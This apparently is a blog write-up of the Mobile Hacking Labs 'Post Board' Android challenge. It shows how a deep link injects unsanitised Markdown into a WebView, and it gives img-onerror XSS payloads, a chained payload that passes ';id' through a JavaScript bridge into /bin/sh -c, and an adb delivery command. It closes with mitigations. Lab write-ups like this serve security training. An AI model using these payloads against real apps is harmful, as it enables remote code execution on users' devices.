---
title: "Post Board - Mobile Hacking Labs (WebView XSS → Command Injection RCE)"
published: 2026-02-05
description: "A full walkthrough of the Mobile Hacking Labs Post Board challenge: a deep link injects unsanitised Markdown into a JavaScript-enabled WebView (XSS), and the exposed WebAppInterface bridge forwards attacker input into a shell command built by concatenation - chaining HTML injection to full remote code execution."
tags: [android, mobile-hacking-lab, mhl, webview, xss, command-injection, javascript-bridge, deep-link, rce, reverse-engineering]
category: "mobile"
chain: ["Deep link postboard://postmessage", "unsanitised Markdown → HTML injection", "img onerror → XSS in WebView", "WebAppInterface.postCowsayMessage(';id')", "/bin/sh -c concatenation → RCE"]
draft: false
---

## The challenge

Post Board is a Mobile Hacking Labs WebView challenge. The target app is `com.mobilehackinglab.postboard`, a simple message board that renders user posts written in Markdown. The task is to climb from "inject some HTML" all the way to remote code execution, and the app obligingly provides every rung of the ladder: an exported deep link, a WebView that renders unsanitised input, a native bridge, and a shell command built by string concatenation.

Tools: **jadx-gui** for the static review, and **adb** to deliver the deep link.

## The deep link and the WebView

Open the APK in **jadx-gui**. `MainActivity` is exported with a `BROWSABLE` deep link:

```xml
<activity android:name="com.mobilehackinglab.postboard.MainActivity" android:exported="true">
  <intent-filter>
    <action android:name="android.intent.action.VIEW"/>
    <category android:name="android.intent.category.DEFAULT"/>
    <category android:name="android.intent.category.BROWSABLE"/>
    <data android:scheme="postboard" android:host="postmessage"/>
  </intent-filter>
</activity>
```

So `postboard://postmessage` is reachable from outside. Inside `MainActivity`, the WebView has JavaScript enabled and attaches a native bridge, then the deep-link handler **Base64-decodes the path and injects it straight into the page**:

```java
webView.getSettings().setJavaScriptEnabled(true);
webView.addJavascriptInterface(new WebAppInterface(), "WebAppInterface");
// handleIntent():
webView.loadUrl("javascript:WebAppInterface.postMarkdownMessage('" + message + "')");
```

That last line is the opening: `message` comes from the deep link, decoded and dropped into a `javascript:` string with no escaping.

## Step 1 - HTML injection

`WebAppInterface.postMarkdownMessage()` converts Markdown to HTML with a handful of regex replacements - not a real sanitiser. So raw HTML survives. The first probe confirms the WebView renders injected tags:

```html
<u>test</u>
```

The word "test" renders underlined - the markup was interpreted, not escaped.

## Step 2 - escalating to XSS

If HTML is rendered, JavaScript follows. An image tag with a broken `src` fires its `onerror` handler:

```html
anystring<img src=x onerror=alert('xss')>
```

The alert pops - we now have arbitrary JavaScript execution inside the WebView, which means we can call the native bridge.

## Step 3 - the bridge to a shell

`WebAppInterface` exposes `postCowsayMessage()`, which hands its input to `CowsayUtil.runCowsay()`, and that is where the real bug lives - the command is assembled by **concatenation** and run through `/bin/sh -c`:

```java
// CowsayUtil.runCowsay()
String[] command = {"/bin/sh", "-c", CowsayUtil.scriptPath + ' ' + message};
Process process = Runtime.getRuntime().exec(command);
```

Because our input is concatenated into a `sh -c` string, a shell metacharacter like `;` lets us terminate `cowsay` and run our own command. This is classic **command injection**.

## The full chain

Putting the three steps together, a single XSS payload reaches through the bridge into the shell:

```html
anystring<img src=x onerror="window.WebAppInterface.postCowsayMessage(';id')">
```

1. The `<img src=x>` fails to load, firing `onerror`.
2. `onerror` calls `WebAppInterface.postCowsayMessage(';id')` over the bridge.
3. `runCowsay` builds `"/bin/sh -c <cowsayPath> ;id"`; the `;` ends the cowsay command and runs `id`.

## Running it

The deep link carries the Base64-encoded payload. Fire it with `adb` (a real attacker delivers the link to the victim):

```bash
# PAYLOAD = anystring<img src=x onerror="window.WebAppInterface.postCowsayMessage(';id')">
adb shell am start -a android.intent.action.VIEW \
  -d "postboard://postmessage/$(echo -n "$PAYLOAD" | base64 -w0)" \
  com.mobilehackinglab.postboard/.MainActivity
```

The app decodes the payload, injects it into the WebView, the `onerror` XSS fires, the bridge runs the injected shell command, and the output of `id` (the app's uid/gid) appears as a new message on the board - RCE confirmed. Any command can replace `id`.

## Mitigations

- **Sanitise on the way into the WebView.** Convert Markdown with a trusted library that escapes/sanitises HTML; never build a `javascript:` string from user input by concatenation.
- **Never build shell commands by concatenation.** Use `ProcessBuilder` with an argument array so user input cannot be interpreted as separate commands - and avoid shelling out to user-controlled data at all.
- **Minimise the JavaScript interface.** Expose only essential, non-dangerous methods, and keep `addJavascriptInterface` off any WebView that renders untrusted content.
- **Treat the deep link as untrusted input** end to end - decoding it does not make it safe.
